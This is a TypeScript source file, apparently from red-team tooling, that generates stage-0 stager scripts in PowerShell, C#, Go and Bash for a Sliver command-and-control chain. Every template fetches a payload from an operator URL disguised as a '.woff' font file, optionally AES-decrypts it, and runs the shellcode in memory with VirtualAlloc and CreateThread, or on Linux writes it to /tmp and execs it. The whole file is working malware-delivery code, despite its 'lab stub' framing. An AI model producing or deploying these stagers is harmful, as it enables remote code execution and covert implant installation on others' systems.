/**
 * Stage-0 (stager) templates for the delivery chain in docs/LOADER_AV_OPSEC_PLAN.md
 * §4.3: fetch the stage-2 payload from a Sliver stage listener (any path ending
 * in `stager_file_ext`, default `.woff`), optionally AES-128-CBC/PKCS7 decrypt
 * it, then execute the shellcode from memory.
 *
 * Honest scope: these are lab stubs. Public AV/EDR flags every one of them
 * (PowerShell downloads, `VirtualAlloc`+`CreateThread` patterns, stock msfvenom
 * stagers). The goal is keeping the multi-MB Go implant off disk, not bypassing
 * detection — measure with docs/DETECTION_LAB.md.
 */

export type Stage0Lang = 'powershell' | 'csharp' | 'go' | 'bash'

export interface Stage0Options {
  /** HTTP(S) URL served by the stage listener (should end in .woff by default). */
  url: string
  /** Optional Sliver AES key/IV (16 bytes each, hex without separators). */
  aesKey?: string
  aesIv?: string
}

export const STAGE0_LANGS: Stage0Lang[] = ['powershell', 'csharp', 'go', 'bash']

/** Used while the operator has not typed a URL yet. */
export const STAGE0_DEFAULT_URL = 'http://127.0.0.1:8443/update.woff'

export function stage0Template(lang: Stage0Lang, opts: Stage0Options): string {
  const url = (opts.url || '').trim() || STAGE0_DEFAULT_URL
  const key = (opts.aesKey || '').trim()
  // NOTE: Sliver prepends the random IV to the blob (util.PreludeEncrypt), so the
  // templates read it from the payload; opts.aesIv is informational only.
  switch (lang) {
    case 'powershell':
      return powershellStager(url, key)
    case 'csharp':
      return csharpStager(url, key)
    case 'go':
      return goStager(url, key)
    case 'bash':
      return bashStager(url, key)
    default:
      return ''
  }
}

export function stage0Filename(lang: Stage0Lang): string {
  switch (lang) {
    case 'powershell':
      return 'stage0.ps1'
    case 'csharp':
      return 'stage0.cs'
    case 'go':
      return 'stage0.go'
    case 'bash':
      return 'stage0.sh'
    default:
      return 'stage0.txt'
  }
}

/** PowerShell: download, optional AES decrypt, VirtualAlloc/CreateThread. */
function powershellStager(url: string, key: string): string {
  const lines = [
    '# stage0.ps1 - fetch + execute the stage-2 shellcode in memory (lab stub).',
    '# AV note: DownloadData + VirtualAlloc/CreateThread is signatured. Measure it',
    '# (docs/DETECTION_LAB.md) instead of trusting it.',
    "$ErrorActionPreference = 'Stop'",
    "$url = '" + url + "'",
    '$buf = (New-Object Net.WebClient).DownloadData($url)',
  ]
  if (key) {
    lines.push(
      '# Sliver prepends the random IV (16 bytes) to the blob and uses the raw key',
      '# string as key bytes (ASCII 16/24/32 bytes), not a hex-decoded key.',
      '$aes = [System.Security.Cryptography.Aes]::Create()',
      "$aes.Mode = 'CBC'",
      "$aes.Padding = 'PKCS7'",
      "$aes.Key = [System.Text.Encoding]::UTF8.GetBytes('" + key + "')",
      '$iv = [byte[]]$buf[0..15]',
      '$ct = [byte[]]$buf[16..($buf.Length - 1)]',
      '$buf = $aes.CreateDecryptor($aes.Key, $iv).TransformFinalBlock($ct, 0, $ct.Length)',
    )
  } else {
    lines.push('# Payload is not AES-encrypted (no --aes-encrypt-key on the listener)')
  }
  lines.push(
    "$sig = @'",
    '[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr VirtualAlloc(IntPtr a, uint len, uint type, uint prot);',
    '[DllImport("kernel32.dll")] public static extern IntPtr CreateThread(IntPtr a, uint len, IntPtr start, IntPtr param, uint flags, IntPtr id);',
    '[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);',
    "'@",
    "$k32 = Add-Type -MemberDefinition $sig -Name 'K32' -Namespace 'S' -PassThru",
    '$mem = $k32::VirtualAlloc([IntPtr]::Zero, [uint32]$buf.Length, 0x3000, 0x40)',
    '[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $mem, $buf.Length)',
    '$th = $k32::CreateThread([IntPtr]::Zero, 0, $mem, [IntPtr]::Zero, 0, [IntPtr]::Zero)',
    '[void]$k32::WaitForSingleObject($th, 0xFFFFFFFF)',
    '',
  )
  return lines.join('\n')
}


/** C#: same flow, compiled with csc. */
function csharpStager(url: string, key: string): string {
  const lines = [
    '// stage0.cs - fetch + execute stage-2 shellcode from memory (lab stub).',
    '//   csc /out:stage0.exe /platform:x64 stage0.cs',
    '// AV note: DownloadData + VirtualAlloc/CreateThread is a signatured shape.',
    'using System;',
    'using System.Net;',
    'using System.Runtime.InteropServices;',
    'using System.Security.Cryptography;',
    'using System.Text;',
    '',
    'static class Stage0',
    '{',
    '    [DllImport("kernel32.dll", SetLastError = true)]',
    '    static extern IntPtr VirtualAlloc(IntPtr addr, uint size, uint type, uint protect);',
    '    [DllImport("kernel32.dll")]',
    '    static extern IntPtr CreateThread(IntPtr attrs, uint stack, IntPtr start, IntPtr param, uint flags, IntPtr id);',
    '    [DllImport("kernel32.dll")]',
    '    static extern uint WaitForSingleObject(IntPtr handle, uint ms);',
    '',
    '    static void Main()',
    '    {',
    '        var buf = new WebClient().DownloadData("' + url + '");',
  ]
  if (key) {
    lines.push(
      '        using (var aes = Aes.Create())',
      '        {',
      '            aes.Mode = CipherMode.CBC;',
      '            aes.Padding = PaddingMode.PKCS7;',
      '            // Sliver prepends the IV (16 bytes) and uses the raw ASCII key.',
      '            aes.Key = Encoding.UTF8.GetBytes("' + key + '");',
      '            var iv = new byte[16];',
      '            Buffer.BlockCopy(buf, 0, iv, 0, 16);',
      '            var ct = new byte[buf.Length - 16];',
      '            Buffer.BlockCopy(buf, 16, ct, 0, ct.Length);',
      '            using var dec = aes.CreateDecryptor(aes.Key, iv);',
      '            buf = dec.TransformFinalBlock(ct, 0, ct.Length);',
      '        }',
    )
  } else {
    lines.push('        // Payload is not AES-encrypted.')
  }
  lines.push(
    '        var mem = VirtualAlloc(IntPtr.Zero, (uint)buf.Length, 0x3000, 0x40);',
    '        Marshal.Copy(buf, 0, mem, buf.Length);',
    '        var thread = CreateThread(IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);',
    '        WaitForSingleObject(thread, 0xFFFFFFFF);',
    '    }',
    '}',
    '',
  )
  return lines.join('\n')
}


/** Go: windows/amd64 build with syscall VirtualAlloc/CreateThread. */
function goStager(url: string, key: string): string {
  const imports = ['"io"', '"net/http"', '"syscall"', '"unsafe"']
  if (key) {
    imports.unshift('"crypto/aes"', '"crypto/cipher"')
  }
  const body = [
    '    resp, err := http.Get("' + url + '")',
    '    if err != nil {',
    '        return',
    '    }',
    '    defer resp.Body.Close()',
    '    payload, err := io.ReadAll(resp.Body)',
    '    if err != nil || len(payload) == 0 {',
    '        return',
    '    }',
  ]
  if (key) {
    body.push(
      '    // Sliver prepends the random IV (16 bytes) and uses the raw ASCII key.',
      '    if len(payload) < 2*aes.BlockSize {',
      '        return',
      '    }',
      '    ivb := payload[:aes.BlockSize]',
      '    payload = payload[aes.BlockSize:]',
      '    block, err := aes.NewCipher([]byte("' + key + '"))',
      '    if err != nil {',
      '        return',
      '    }',
      '    if len(payload)%aes.BlockSize != 0 {',
      '        return',
      '    }',
      '    cipher.NewCBCDecrypter(block, ivb).CryptBlocks(payload, payload)',
      '    // strip PKCS7 padding',
      '    if n := int(payload[len(payload)-1]); n > 0 && n <= aes.BlockSize {',
      '        payload = payload[:len(payload)-n]',
      '    }',
    )
  }
  body.push(
    '    mem, _, _ := procVirtualAlloc.Call(0, uintptr(len(payload)), 0x3000, 0x40)',
    '    if mem == 0 {',
    '        return',
    '    }',
    '    copy(unsafe.Slice((*byte)(unsafe.Pointer(mem)), len(payload)), payload)',
    '    th, _, _ := procCreateThread.Call(0, 0, mem, 0, 0, 0)',
    '    procWaitForSingleObject.Call(th, 0xFFFFFFFF)',
    '}',
    '',
  )
  const head = [
    '//go:build windows && amd64',
    '',
    '// stage0.go - fetch + execute stage-2 shellcode in memory (lab stub).',
    '// Build: GOOS=windows GOARCH=amd64 go build -ldflags "-s -w" -o stage0.exe stage0.go',
    '// AV note: this shape (HTTP GET + VirtualAlloc/CreateThread) is signatured.',
    'package main',
    '',
    'import (',
    ...imports.map((i) => '    ' + i),
    ')',
    '',
    'var (',
    '    kernel32                = syscall.NewLazyDLL("kernel32.dll")',
    '    procVirtualAlloc        = kernel32.NewProc("VirtualAlloc")',
    '    procCreateThread        = kernel32.NewProc("CreateThread")',
    '    procWaitForSingleObject = kernel32.NewProc("WaitForSingleObject")',
    ')',
    '',
    'func main() {',
  ]
  // Emit gofmt-clean tabs: the template source above uses 4-space indents so it
  // stays readable inside this file.
  return head.concat(body).map(indentTabs).join('\n')
}

/** Converts leading 4-space indentation to tabs (gofmt style). */
function indentTabs(line: string): string {
  const m = /^( +)/.exec(line)
  if (!m) return line
  return '\t'.repeat(Math.floor(m[1].length / 4)) + line.slice(m[1].length)
}

/** Bash: curl + optional openssl AES-128-CBC, then exec from disk. */
function bashStager(url: string, key: string): string {
  const lines = [
    '#!/usr/bin/env bash',
    '# stage0.sh - Linux stage-0 stub: fetch the stage-2 ELF/shellcode and run it.',
    '# Lab stub: it writes to disk (memfd + exec is a next step) and static scans',
    '# flag it. Measure it, do not trust it.',
    'set -euo pipefail',
    "url='" + url + "'",
    'tmp="$(mktemp /tmp/.stage0.XXXXXX)"',
    "trap 'rm -f \"$tmp\"' EXIT",
    'curl -fsSL "$url" -o "$tmp"',
  ]
  if (key) {
    lines.push(
      '# Sliver prepends the IV (16 bytes) and uses the raw ASCII key; openssl',
      '# -K/-iv want hex, so hex-encode the key and read the IV from the blob.',
      "khex=\"$(printf %s '" + key + "' | xxd -p -c 256)\"",
      'ivhex="$(head -c 16 "$tmp" | xxd -p -c 256)"',
      'tail -c +17 "$tmp" > "$tmp.ct"',
      'openssl enc -d -aes-128-cbc -K "$khex" -iv "$ivhex" -in "$tmp.ct" -out "$tmp"',
      'rm -f "$tmp.ct"',
    )
  } else {
    lines.push('# Payload is not AES-encrypted.')
  }
  lines.push('chmod +x "$tmp"', 'exec "$tmp"', '')
  return lines.join('\n')
}

